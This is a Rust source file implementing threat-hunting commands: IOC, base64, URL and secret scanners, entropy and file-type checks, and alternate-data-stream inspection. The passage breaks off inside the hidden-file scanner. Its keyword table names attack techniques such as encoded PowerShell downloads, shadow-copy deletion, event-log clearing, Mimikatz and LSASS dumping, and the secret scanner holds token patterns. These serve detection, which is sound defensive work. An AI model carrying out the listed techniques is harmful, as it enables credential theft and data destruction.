


use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

use crate::commands::{cmd, first_positional, flag_value};
use crate::shell::{CommandSpec, Shell};
use crate::state::Access;
use crate::util;

pub fn commands() -> Vec<CommandSpec> {
    vec![
        cmd("iocscan", "iocscan <path>", "Scan text files for IPs, URLs, hashes and emails", "Threat Hunting", Access::User, c_iocscan),
        cmd("suspiciousstrings", "suspiciousstrings <path>", "Find suspicious command and script patterns", "Threat Hunting", Access::User, c_suspiciousstrings),
        cmd("scriptscan", "scriptscan <file>", "Audit a script file for risky constructs", "Threat Hunting", Access::User, c_scriptscan),
        cmd("base64scan", "base64scan <path>", "Find and decode base64 blobs in files", "Threat Hunting", Access::User, c_base64scan),
        cmd("urlscan", "urlscan <path>", "Extract and summarize URLs from text files", "Threat Hunting", Access::User, c_urlscan),
        cmd("apikeyscan", "apikeyscan <path>", "Scan files for exposed secrets and API keys", "Threat Hunting", Access::User, c_apikeyscan),
        cmd("entropycheck", "entropycheck <path> [--min <bits>]", "Find high-entropy (packed or encrypted) files", "Threat Hunting", Access::User, c_entropycheck),
        cmd("doubleext", "doubleext <path>", "Find double-extension and spoofed-type files", "Threat Hunting", Access::User, c_doubleext),
        cmd("filetypecheck", "filetypecheck <path>", "Compare file magic bytes with extensions", "Threat Hunting", Access::User, c_filetypecheck),
        cmd("adscheck", "adscheck [path]", "Find NTFS alternate data streams", "Threat Hunting", Access::User, c_adscheck),
        cmd("hiddenscan", "hiddenscan [path]", "List hidden and system files and folders", "Threat Hunting", Access::User, c_hiddenscan),
        cmd("recentfiles", "recentfiles [path] [--days N]", "List recently modified files", "Threat Hunting", Access::User, c_recentfiles),
        cmd("executablescan", "executablescan <path>", "Inventory executable and script files with hashes", "Threat Hunting", Access::User, c_executablescan),
        cmd("startupfolders", "startupfolders", "List Startup folder contents", "Threat Hunting", Access::User, c_startupfolders),
        cmd("tempfiles", "tempfiles [--days N]", "List recent executables and scripts in temp folders", "Threat Hunting", Access::User, c_tempfiles),
        cmd("prefetchview", "prefetchview [--count N]", "List Windows Prefetch execution artifacts", "Threat Hunting", Access::User, c_prefetchview),
        cmd("recentdocs", "recentdocs [--count N]", "List recent document shortcuts", "Threat Hunting", Access::User, c_recentdocs),
        cmd("jumplistview", "jumplistview", "List Jump List automatic and custom destinations", "Threat Hunting", Access::User, c_jumplistview),
        cmd("evtxfiles", "evtxfiles [--count N]", "List Windows event log files by size", "Threat Hunting", Access::User, c_evtxfiles),
        cmd("amcacheview", "amcacheview", "Inspect Amcache and RecentFileCache artifacts", "Threat Hunting", Access::User, c_amcacheview),
    ]
}





fn read_head(path: &Path, max: usize) -> Vec<u8> {
    let Ok(file) = fs::File::open(path) else { return Vec::new() };
    let mut buf = Vec::new();
    let _ = file.take(max as u64).read_to_end(&mut buf);
    buf
}

fn looks_binary(head: &[u8]) -> bool {
    head.iter().take(1024).any(|&b| b == 0)
}


fn read_text_limited(path: &Path, max: usize) -> Option<String> {
    let data = read_head(path, max);
    if data.is_empty() || looks_binary(&data) {
        return None;
    }
    Some(String::from_utf8_lossy(&data).into_owned())
}

fn truncate(s: &str, max: usize) -> String {
    let t = s.trim();
    if t.chars().count() <= max {
        t.to_string()
    } else {
        let mut out: String = t.chars().take(max.saturating_sub(3)).collect();
        out.push_str("...");
        out
    }
}

fn resolve_root(shell: &Shell, raw: &str) -> Result<PathBuf, String> {
    let path = util::resolve_path(&shell.cwd, raw);
    if !path.exists() {
        return Err(format!("Path not found: {}", path.display()));
    }
    Ok(path)
}

fn keyword_table() -> Vec<(&'static str, &'static str)> {
    vec![
        ("powershell encoded command", "-encodedcommand"),
        ("powershell -enc", "powershell -enc"),
        ("powershell -e ", "powershell -e "),
        ("frombase64string", "frombase64string"),
        ("downloadstring", "downloadstring"),
        ("downloadfile", "downloadfile"),
        ("webclient", "webclient"),
        ("invoke-expression", "invoke-expression"),
        ("iex", "iex("),
        ("hidden window", "-windowstyle hidden"),
        ("hidden window", "-w hidden"),
        ("executionpolicy bypass", "executionpolicy bypass"),
        ("executionpolicy bypass", "-ep bypass"),
        ("executionpolicy bypass", "-exec bypass"),
        ("certutil urlcache", "certutil -urlcache"),
        ("certutil decode", "certutil -decode"),
        ("bitsadmin transfer", "bitsadmin /transfer"),
        ("mshta", "mshta "),
        ("regsvr32 scrobj", "regsvr32 /s"),
        ("rundll32 javascript", "rundll32 javascript"),
        ("wmic process create", "wmic process call create"),
        ("scheduled task creation", "schtasks /create"),
        ("registry run key", "reg add"),
        ("service creation", "sc create"),
        ("service creation", "new-service"),
        ("shadow copy deletion", "vssadmin delete"),
        ("backup deletion", "wbadmin delete"),
        ("boot configuration change", "bcdedit /set"),
        ("event log clear", "wevtutil cl"),
        ("firewall disable", "netsh advfirewall set"),
        ("local user creation", "net user /add"),
        ("admin group add", "net localgroup administrators /add"),
        ("defender disable", "set-mppreference -disable"),
        ("defender exclusion", "add-mppreference -exclusion"),
        ("credential dumping", "mimikatz"),
        ("credential dumping", "sekurlsa"),
        ("lsass access", "lsass"),
        ("lsass dump", "comsvcs.dll"),
        ("process dump", "procdump"),
        ("ntds extraction", "ntds.dit"),
        ("hidden attribute", "attrib +h"),
        ("acl modification", "icacls "),
        ("ownership change", "takeown "),
        ("shell execute", "shell.application"),
        ("wscript shell", "wscript.shell"),
        ("xmlhttp", "msxml2.xmlhttp"),
        ("winhttp", "winhttprequest"),
        ("adodb stream", "adodb.stream"),
        ("base64 decode", "base64"),
    ]
}





fn is_ipv4_token(tok: &str) -> bool {
    let parts: Vec<&str> = tok.split('.').collect();
    if parts.len() != 4 {
        return false;
    }
    parts.iter().all(|p| {
        !p.is_empty()
            && p.len() <= 3
            && p.chars().all(|c| c.is_ascii_digit())
            && p.parse::<u16>().map(|n| n <= 255).unwrap_or(false)
    })
}

fn is_private_ip(ip: &str) -> bool {
    let octets: Vec<u16> = ip.split('.').filter_map(|p| p.parse().ok()).collect();
    if octets.len() != 4 {
        return true;
    }
    match octets[0] {
        0 | 10 | 127 => true,
        169 if octets[1] == 254 => true,
        172 if (16..=31).contains(&octets[1]) => true,
        192 if octets[1] == 168 => true,
        100 if (64..=127).contains(&octets[1]) => true,
        _ => false,
    }
}

fn trim_token(tok: &str) -> &str {
    let t = tok.trim_end_matches(|c: char| ".:!?".contains(c));
    let t = t.trim_matches(|c: char| "()[]{}<>\"',;".contains(c));
    t.trim_end_matches(|c: char| ".:!?".contains(c))
}

fn c_iocscan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: iocscan <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 1500);
    let mut found: BTreeMap<String, (&'static str, String, usize)> = BTreeMap::new();
    let mut scanned = 0usize;
    for file in &files {
        let Some(text) = read_text_limited(file, 512 * 1024) else { continue };
        scanned += 1;
        let shown = util::path_to_string(file);
        for raw_tok in text.split(|c: char| c.is_whitespace() || "()[]{}<>\",;".contains(c)) {
            let tok = trim_token(raw_tok);
            if tok.len() < 7 {
                continue;
            }
            let kind = if let Some(rest) = tok.strip_prefix("http://").or_else(|| tok.strip_prefix("https://")) {
                if rest.len() >= 4 { Some("URL") } else { None }
            } else if tok.contains('@') && !tok.starts_with('@') {
                let after = tok.rsplit('@').next().unwrap_or("");
                if after.contains('.') && !after.starts_with('.') && !after.ends_with('.') {
                    Some("Email")
                } else {
                    None
                }
            } else if (tok.len() == 32 || tok.len() == 40 || tok.len() == 64)
                && tok.chars().all(|c| c.is_ascii_hexdigit())
            {
                Some("Hash")
            } else if is_ipv4_token(tok) {
                if is_private_ip(tok) { None } else { Some("Public IP") }
            } else {
                None
            };
            if let Some(kind) = kind {
                found
                    .entry(tok.to_string())
                    .and_modify(|e| e.2 += 1)
                    .or_insert((kind, shown.clone(), 1));
            }
        }
    }
    println!("Path: {}", root.display());
    println!("Text files scanned: {} | indicators found: {}", scanned, found.len());
    let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
    for (kind, _, _) in found.values() {
        *counts.entry(kind).or_insert(0) += 1;
    }
    for (kind, n) in &counts {
        println!("  {}: {}", kind, n);
    }
    for (value, (kind, file, count)) in found.iter().take(60) {
        println!("  [{}] {} (x{}) <- {}", kind, truncate(value, 90), count, truncate(file, 70));
    }
    if found.len() > 60 {
        println!("  ... ({} more indicators not shown)", found.len() - 60);
    }
    if found.is_empty() {
        println!("Result: no indicators found.");
    } else {
        println!("Note: review each indicator in context before acting on it.");
    }
    Ok(())
}





fn c_suspiciousstrings(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: suspiciousstrings <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 1500);
    let table = keyword_table();
    let mut hits: Vec<(String, String, String)> = Vec::new();
    let mut seen: BTreeSet<(String, String)> = BTreeSet::new();
    let mut scanned = 0usize;
    let mut flagged_files: BTreeSet<String> = BTreeSet::new();
    for file in &files {
        let Some(text) = read_text_limited(file, 512 * 1024) else { continue };
        scanned += 1;
        let shown = util::path_to_string(file);
        for (line_no, line) in text.lines().enumerate() {
            let lower = line.to_ascii_lowercase();
            for (label, needle) in &table {
                if lower.contains(needle) {
                    let key = (shown.clone(), label.to_string());
                    if seen.insert(key) {
                        flagged_files.insert(shown.clone());
                        hits.push((
                            label.to_string(),
                            format!("{}:{}", shown, line_no + 1),
                            truncate(line, 110),
                        ));
                    }
                }
            }
            if hits.len() >= 200 {
                break;
            }
        }
    }
    println!("Path: {}", root.display());
    println!("Text files scanned: {} | matches: {} | files flagged: {}", scanned, hits.len(), flagged_files.len());
    for (label, loc, snippet) in hits.iter().take(60) {
        println!("  [{}] {}", label, loc);
        println!("      {}", snippet);
    }
    if hits.len() > 60 {
        println!("  ... ({} more matches not shown)", hits.len() - 60);
    }
    if hits.is_empty() {
        println!("Result: no suspicious patterns found.");
    } else {
        println!("Note: patterns are heuristic; verify matches manually.");
    }
    Ok(())
}





fn scan_text_matches(text: &str) -> (Vec<(String, usize, String)>, Vec<String>, usize) {
    let table = keyword_table();
    let mut matches: Vec<(String, usize, String)> = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();
    let mut urls: BTreeSet<String> = BTreeSet::new();
    let mut b64_count = 0usize;
    for (line_no, line) in text.lines().enumerate() {
        let lower = line.to_ascii_lowercase();
        for (label, needle) in &table {
            if lower.contains(needle) && seen.insert(label.to_string()) {
                matches.push((label.to_string(), line_no + 1, truncate(line, 110)));
            }
        }
        for tok in line.split(|c: char| c.is_whitespace() || "\"'()[]{}<>,;".contains(c)) {
            let t = trim_token(tok);
            if let Some(rest) = t.strip_prefix("http://").or_else(|| t.strip_prefix("https://")) {
                if rest.len() >= 4 {
                    urls.insert(truncate(t, 120));
                }
            }
            if t.len() >= 40
                && t.chars().all(|c| c.is_ascii_alphanumeric() || "+/=".contains(c))
                && t.chars().any(|c| c.is_ascii_digit() || c == '+' || c == '/')
            {
                b64_count += 1;
            }
        }
    }
    (matches, urls.into_iter().collect(), b64_count)
}

fn c_scriptscan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing file. Usage: scriptscan <file>".to_string())?;
    let path = resolve_root(shell, &raw)?;
    if !path.is_file() {
        return Err(format!("Not a file: {}", path.display()));
    }
    let text = fs::read_to_string(&path).map_err(|e| format!("Cannot read '{}': {}", path.display(), e))?;
    let meta = fs::metadata(&path).map_err(|e| e.to_string())?;
    let (matches, urls, b64_count) = scan_text_matches(&text);
    let lines = text.lines().count();
    let non_empty = text.lines().filter(|l| !l.trim().is_empty()).count();
    println!("File: {}", path.display());
    println!("Size: {} bytes | lines: {} | non-empty: {}", meta.len(), lines, non_empty);
    println!("SHA-256: {}", util::hash_file(&path, "sha256").unwrap_or_else(|_| "(unavailable)".into()));
    println!("Suspicious constructs: {}", matches.len());
    for (label, line_no, snippet) in matches.iter().take(30) {
        println!("  line {}: [{}] {}", line_no, label, snippet);
    }
    println!("Embedded URLs: {}", urls.len());
    for u in urls.iter().take(15) {
        println!("  {}", u);
    }
    println!("Long base64-like tokens: {}", b64_count);
    let verdict = if matches.len() >= 3 || (matches.iter().any(|(l, _, _)| l.contains("encoded") || l.contains("download") || l.contains("credential")) && b64_count > 0) {
        "HIGH - multiple risky constructs found"
    } else if !matches.is_empty() || !urls.is_empty() {
        "MEDIUM - review flagged constructs"
    } else {
        "LOW - no risky constructs detected"
    };
    println!("Verdict: {}", verdict);
    Ok(())
}





fn c_base64scan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: base64scan <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 1500);
    let mut results: Vec<(String, String, String, bool)> = Vec::new();
    let mut scanned = 0usize;
    for file in &files {
        let Some(text) = read_text_limited(file, 512 * 1024) else { continue };
        scanned += 1;
        let shown = util::path_to_string(file);
        let mut seen_tokens: BTreeSet<String> = BTreeSet::new();
        for tok in text.split(|c: char| c.is_whitespace() || "\"'()[]{}<>,;".contains(c)) {
            let t = trim_token(tok);
            if t.len() < 32 || !t.chars().all(|c| c.is_ascii_alphanumeric() || "+/=".contains(c)) {
                continue;
            }
            if !t.chars().any(|c| c.is_ascii_digit() || c == '+' || c == '/') {
                continue;
            }
            if !seen_tokens.insert(t.to_string()) {
                continue;
            }
            let Ok(decoded) = crate::commands::dev::base64_decode(t) else { continue };
            if decoded.len() < 8 {
                continue;
            }
            let printable = decoded.iter().filter(|&&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..=0x7e).contains(&b)).count();
            if printable * 10 < decoded.len() * 8 {
                continue;
            }
            let preview = String::from_utf8_lossy(&decoded);
            let lower = preview.to_ascii_lowercase();
            let suspicious = ["powershell", "http://", "https://", "cmd.exe", "download", "iex", "-enc", "wscript", "shell", "mimikatz", "lsass"]
                .iter()
                .any(|k| lower.contains(k));
            results.push((
                shown.clone(),
                format!("{}...", util::truncate_chars(t, 24)),
                truncate(&preview.replace(['\r', '\n', '\t'], " "), 100),
                suspicious,
            ));
            if results.len() >= 200 {
                break;
            }
        }
        if results.len() >= 200 {
            break;
        }
    }
    let suspicious_count = results.iter().filter(|r| r.3).count();
    println!("Path: {}", root.display());
    println!("Text files scanned: {} | decodable base64 blobs: {} | suspicious: {}", scanned, results.len(), suspicious_count);
    for (file, token, preview, suspicious) in results.iter().take(40) {
        let tag = if *suspicious { "SUSPICIOUS" } else { "decoded" };
        println!("  [{}] {} ({})", tag, file, token);
        println!("      -> {}", preview);
    }
    if results.len() > 40 {
        println!("  ... ({} more blobs not shown)", results.len() - 40);
    }
    if results.is_empty() {
        println!("Result: no decodable base64 blobs found.");
    }
    Ok(())
}





fn c_urlscan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: urlscan <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 1500);
    let mut urls: BTreeMap<String, (usize, String)> = BTreeMap::new();
    let mut scanned = 0usize;
    for file in &files {
        let Some(text) = read_text_limited(file, 512 * 1024) else { continue };
        scanned += 1;
        let shown = util::path_to_string(file);
        for tok in text.split(|c: char| c.is_whitespace() || "\"'()[]{}<>,;`".contains(c)) {
            let t = trim_token(tok);
            if let Some(rest) = t.strip_prefix("http://").or_else(|| t.strip_prefix("https://")) {
                if rest.len() >= 4 {
                    urls.entry(truncate(t, 200))
                        .and_modify(|e| e.0 += 1)
                        .or_insert((1, shown.clone()));
                }
            }
        }
    }
    println!("Path: {}", root.display());
    println!("Text files scanned: {} | unique URLs: {}", scanned, urls.len());
    for (url, (count, file)) in urls.iter().take(80) {
        let mut notes: Vec<&str> = Vec::new();
        if url.starts_with("http://") {
            notes.push("cleartext");
        }
        let host = url.split("://").nth(1).unwrap_or("").split('/').next().unwrap_or("");
        let host_only = host.split(':').next().unwrap_or("");
        if is_ipv4_token(host_only) {
            notes.push("IP-literal");
        }
        let suffix = if notes.is_empty() { String::new() } else { format!(" [{}]", notes.join(", ")) };
        println!("  {} (x{}){} <- {}", url, count, suffix, truncate(file, 70));
    }
    if urls.len() > 80 {
        println!("  ... ({} more URLs not shown)", urls.len() - 80);
    }
    if urls.is_empty() {
        println!("Result: no URLs found.");
    }
    Ok(())
}





fn mask_secret(value: &str) -> String {
    let chars: Vec<char> = value.chars().collect();
    if chars.len() <= 8 {
        return "*".repeat(chars.len().max(1));
    }
    let head: String = chars.iter().take(4).collect();
    let tail: String = chars.iter().skip(chars.len() - 3).collect();
    format!("{}...{} ({} chars)", head, tail, chars.len())
}

fn is_token_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || "_-./+=".contains(c)
}

fn c_apikeyscan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: apikeyscan <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 1500);
    let mut findings: Vec<(String, usize, String, String)> = Vec::new();
    let mut seen: BTreeSet<(String, usize, String)> = BTreeSet::new();
    let mut scanned = 0usize;
    let mut counts: BTreeMap<String, usize> = BTreeMap::new();
    for file in &files {
        let Some(text) = read_text_limited(file, 512 * 1024) else { continue };
        scanned += 1;
        let shown = util::path_to_string(file);
        for (idx, line) in text.lines().enumerate() {
            let line_no = idx + 1;
            let mut add = |kind: &str, value: &str| {
                if seen.insert((shown.clone(), line_no, kind.to_string())) {
                    *counts.entry(kind.to_string()).or_insert(0) += 1;
                    findings.push((kind.to_string(), line_no, mask_secret(value), shown.clone()));
                }
            };
            if line.trim_start().starts_with("-----BEGIN") && line.contains("PRIVATE KEY-----") {
                add("Private key block", "private-key-block");
            }
            for tok in line.split(|c: char| !is_token_char(c)) {
                let t = tok.trim_matches(|c: char| "._-/".contains(c));
                if t.len() < 16 {
                    continue;
                }
                if t.starts_with("AKIA") && t.len() == 20 && t.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit()) {
                    add("AWS access key id", t);
                } else if t.starts_with("ASIA") && t.len() == 20 && t.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit()) {
                    add("AWS temporary access key", t);
                } else if t.starts_with("ghp_") || t.starts_with("gho_") || t.starts_with("ghs_") || t.starts_with("ghr_") || t.starts_with("github_pat_") {
                    add("GitHub token", t);
                } else if t.starts_with("xoxb-") || t.starts_with("xoxp-") || t.starts_with("xoxa-") || t.starts_with("xoxr-") {
                    add("Slack token", t);
                } else if t.starts_with("AIza") && t.len() >= 35 {
                    add("Google API key", t);
                } else if t.starts_with("sk_live_") || t.starts_with("sk_test_") || t.starts_with("rk_live_") {
                    add("Stripe key", t);
                } else if t.starts_with("eyJ") && t.matches('.').count() == 2 && t.len() >= 40 {
                    add("JWT", t);
                } else if t.starts_with("AccountKey=") && t.len() > 30 {
                    add("Azure storage account key", &t["AccountKey=".len()..]);
                }
            }
            let lower = line.to_ascii_lowercase();
            let secret_words = [
                "password", "passwd", "secret", "api_key", "apikey", "api-key",
                "access_token", "auth_token", "client_secret", "private_key", "token",
            ];
            if let Some(pos) = lower.find(|c: char| c == '=' || c == ':') {
                let key = lower[..pos].trim();
                let key_is_identifier = !key.is_empty()
                    && key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-' || c == '.');
                let key_ok = key_is_identifier
                    && secret_words.iter().any(|w| key.ends_with(w) || key == *w || key.ends_with(&format!("_{}", w)));
                if key_ok {
                    let value = line[pos + 1..].trim().trim_matches(|c: char| "\"'`,;".contains(c));
                    let first = value.split_whitespace().next().unwrap_or("");
                    let looks_like_literal = first.len() >= 8
                        && first.len() <= 200
                        && first.chars().all(|c| c.is_ascii_alphanumeric() || "_-./+=!@#$%^&*~?".contains(c))
                        && first.chars().any(|c| c.is_ascii_alphabetic());
                    if looks_like_literal {
                        add("Hard-coded credential", first);
                    }
                }
            }
        }
    }
    println!("Path: {}", root.display());
    println!("Text files scanned: {} | potential secrets: {}", scanned, findings.len());
    for (kind, n) in &counts {
        println!("  {}: {}", kind, n);
    }
    for (kind, line_no, masked, file) in findings.iter().take(60) {
        println!("  [{}] {}:{} -> {}", kind, truncate(file, 70), line_no, masked);
    }
    if findings.len() > 60 {
        println!("  ... ({} more findings not shown)", findings.len() - 60);
    }
    if findings.is_empty() {
        println!("Result: no potential secrets found.");
    } else {
        println!("Note: values are masked. Rotate any real credentials found in source or logs.");
    }
    Ok(())
}





fn c_entropycheck(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &["--min"]).ok_or_else(|| "Missing path. Usage: entropycheck <path> [--min <bits>]".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let min: f64 = flag_value(args, "--min").and_then(|v| v.parse().ok()).unwrap_or(7.2);
    let files = util::walk_files(&root, 4000);
    let mut rows: Vec<(f64, u64, PathBuf)> = Vec::new();
    let mut scanned = 0usize;
    for file in &files {
        let Ok(meta) = fs::metadata(file) else { continue };
        if !meta.is_file() || meta.len() < 512 {
            continue;
        }
        let data = read_head(file, 2 * 1024 * 1024);
        if data.len() < 512 {
            continue;
        }
        scanned += 1;
        let entropy = util::shannon_entropy(&data);
        if entropy >= min {
            rows.push((entropy, meta.len(), file.clone()));
        }
    }
    rows.sort_by(|a, b| b.0.partial_cmp(&a.0).unwrap_or(std::cmp::Ordering::Equal).then_with(|| b.1.cmp(&a.1)));
    println!("Path: {}", root.display());
    println!("Files scanned: {} | files with entropy >= {:.2}: {}", scanned, min, rows.len());
    for (entropy, size, path) in rows.iter().take(25) {
        println!("  {:.3} bits/byte | {:>10} | {}", entropy, util::human_size(*size), util::path_to_string(path));
    }
    if rows.len() > 25 {
        println!("  ... ({} more high-entropy files not shown)", rows.len() - 25);
    }
    if rows.is_empty() {
        println!("Result: no high-entropy files found.");
    } else {
        println!("Note: packed, encrypted or compressed files legitimately have high entropy; review context.");
    }
    Ok(())
}





const DOC_EXTS: &[&str] = &["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "csv", "zip", "rar", "htm", "html", "bmp", "mp3", "mp4"];
const EXEC_EXTS: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse", "hta", "msi", "lnk", "cpl", "jar", "reg", "wsf", "wsh", "dll", "sys"];

fn extension_of(path: &Path) -> String {
    path.extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
}

fn c_doubleext(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: doubleext <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 5000);
    let mut hits: Vec<(String, String)> = Vec::new();
    for file in &files {
        let name = file.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
        let lower = name.to_ascii_lowercase();
        let ext = extension_of(file);
        if let Some(stem) = lower.strip_suffix(&format!(".{}", ext)) {
            if let Some(inner) = stem.rsplit('.').next() {
                if DOC_EXTS.contains(&inner) && EXEC_EXTS.contains(&ext.as_str()) {
                    hits.push((format!("double extension (.{}.{})", inner, ext), util::path_to_string(file)));
                    continue;
                }
            }
        }
        
        if DOC_EXTS.contains(&ext.as_str()) {
            let head = read_head(file, 4);
            if head.starts_with(b"MZ") {
                hits.push(("PE executable with document extension".to_string(), util::path_to_string(file)));
            }
        }
        
        if name.ends_with('.') || name.ends_with(' ') {
            hits.push(("trailing dot or space in filename".to_string(), util::path_to_string(file)));
        }
    }
    println!("Path: {}", root.display());
    println!("Files scanned: {} | suspicious names: {}", files.len(), hits.len());
    for (reason, path) in hits.iter().take(50) {
        println!("  [{}] {}", reason, path);
    }
    if hits.len() > 50 {
        println!("  ... ({} more not shown)", hits.len() - 50);
    }
    if hits.is_empty() {
        println!("Result: no double-extension or spoofed-type files found.");
    }
    Ok(())
}

fn ext_matches_magic(ext: &str, magic: &str) -> bool {
    if magic.contains("PE executable") {
        return matches!(ext, "exe" | "dll" | "sys" | "scr" | "com" | "cpl" | "ocx" | "ax" | "efi" | "mui" | "pif");
    }
    if magic.contains("ZIP archive") {
        return matches!(ext, "zip" | "docx" | "xlsx" | "pptx" | "jar" | "apk" | "odt" | "xps" | "vsix" | "nupkg");
    }
    if magic.contains("PDF") {
        return ext == "pdf";
    }
    if magic.contains("image") {
        return matches!(ext, "png" | "jpg" | "jpeg" | "gif" | "bmp" | "tif" | "tiff" | "webp" | "ico");
    }
    if magic.contains("archive") {
        return matches!(ext, "7z" | "rar" | "gz" | "tgz" | "zip" | "tar" | "iso" | "cab");
    }
    if magic.contains("ELF") {
        return matches!(ext, "elf" | "so" | "bin" | "o" | "");
    }
    if magic.contains("HTML") {
        return matches!(ext, "html" | "htm" | "xhtml" | "shtml" | "mht" | "mhtml");
    }
    true
}

fn c_filetypecheck(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]).ok_or_else(|| "Missing path. Usage: filetypecheck <path>".to_string())?;
    let root = resolve_root(shell, &raw)?;
    let files = util::walk_files(&root, 5000);
    let mut mismatches: Vec<(String, String, String)> = Vec::new();
    let mut scanned = 0usize;
    for file in &files {
        let Ok(meta) = fs::metadata(file) else { continue };
        if !meta.is_file() || meta.len() == 0 {
            continue;
        }
        scanned += 1;
        let head = read_head(file, 32);
        let magic = util::detect_magic(&head);
        let ext = extension_of(file);
        if !ext_matches_magic(&ext, &magic) {
            mismatches.push((format!(".{}", ext), magic, util::path_to_string(file)));
        }
    }
    println!("Path: {}", root.display());
    println!("Files scanned: {} | extension/content mismatches: {}", scanned, mismatches.len());
    for (ext, magic, path) in mismatches.iter().take(40) {
        println!("  ext={} | content={} | {}", ext, magic, path);
    }
    if mismatches.len() > 40 {
        println!("  ... ({} more mismatches not shown)", mismatches.len() - 40);
    }
    if mismatches.is_empty() {
        println!("Result: no obvious extension/content mismatches found.");
    }
    Ok(())
}





fn c_adscheck(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]);
    let target = match raw {
        Some(r) => resolve_root(shell, &r)?,
        None => shell.cwd.clone(),
    };
    let script = format!(
        r##"
$target = {}
$items = @()
try {{
  $item = Get-Item -LiteralPath $target -Force -ErrorAction Stop
  if ($item.PSIsContainer) {{
    $files = @(Get-ChildItem -LiteralPath $target -Recurse -Force -File -ErrorAction SilentlyContinue | Select-Object -First 3000)
  }} else {{
    $files = @($item)
  }}
  foreach ($f in $files) {{
    try {{
      $streams = @(Get-Item -LiteralPath $f.FullName -Stream * -ErrorAction Stop | Where-Object {{ $_.Stream -ne ':$DATA' }})
      foreach ($s in $streams) {{
        $items += [pscustomobject]@{{ File = $f.FullName; Stream = $s.Stream; Length = $s.Length }}
      }}
    }} catch {{ }}
  }}
  "Path: " + $target
  "Files inspected: " + $files.Count + " | alternate data streams: " + $items.Count
  $items | Select-Object -First 40 | ForEach-Object {{ "  {{0}} :: {{1}} ({{2}} bytes)" -f $_.File, $_.Stream, $_.Length }}
  if ($items.Count -gt 40) {{ "  ... (" + ($items.Count - 40) + " more streams not shown)" }}
  if ($items.Count -eq 0) {{ "Result: no alternate data streams found." }}
}} catch {{
  "ADS check failed: " + $_.Exception.Message
}}
"##,
        util::ps_quote(&target.to_string_lossy())
    );
    util::ps_print(&script)
}





#[cfg(windows)]
fn file_attributes(meta: &fs::Metadata) -> u32 {
    use std::os::windows::fs::MetadataExt;
    meta.file_attributes()
}

#[cfg(not(windows))]
fn file_attributes(_meta: &fs::Metadata) -> u32 {
    0
}



fn entry_attributes(name: &std::ffi::OsStr, meta: &fs::Metadata) -> u32 {
    let attrs = file_attributes(meta);
    #[cfg(unix)]
    {
        if name.to_string_lossy().starts_with('.') {
            return attrs | FILE_ATTRIBUTE_HIDDEN;
        }
    }
    let _ = name;
    attrs
}

const FILE_ATTRIBUTE_HIDDEN: u32 = 0x2;
const FILE_ATTRIBUTE_SYSTEM: u32 = 0x4;
const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x400;

fn c_hiddenscan(shell: &mut Shell, args: &[String]) -> Result<(), String> {
    let raw = first_positional(args, &[]);
    let root = match raw {
        Some(r) => resolve_root(shell, &r)?,
        None => shell.cwd.clone(),
    };
    let mut stack = vec![(root.clone(), 0usize)];
    let mut hidden: Vec<(String, String)> = Vec::new();
    let mut visited = 0usize;
    while let Some((dir, depth)) = stack.pop() {
        let Ok(rd) = fs::read_dir(&dir) else { continue };
        for entry in rd.flatten() {
            if visited >= 8000 {
                break;
            }
            visited += 1;
            let path = entry.path();
            let Ok(meta) = fs::symlink_metadata(&path) else { continue };
            let attrs = entry_attributes(&entry.file_name(), &meta);
            let is_dir = meta.is_dir();
            let is_reparse = attrs & FILE_ATTRIBUTE_REPARSE_POINT != 0;
            if attrs & (FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM) != 0 {
                let mut tags: Vec<&str> = Vec::new();
                if attrs & FILE_ATTRIBUTE_HIDDEN != 0 {
                    tags.push("hidden");
                }
                if attrs & FILE_ATTRIBUTE_SYSTEM != 0 {
                    tags.push("system");
                }
                if is_dir {
                    tags.push("dir");
                }
                if is_reparse {
                    tags.push("reparse");
                }
                hidden.push((tags.join("+"), util::path_to_string(&path)));
            }
            if is_dir && !is_reparse && depth < 8 {
                stack.push((path, depth + 1));
            }
        }
        if visited >= 8000 {
            break;
        }
    }
    println!("Path: {}", root.display());
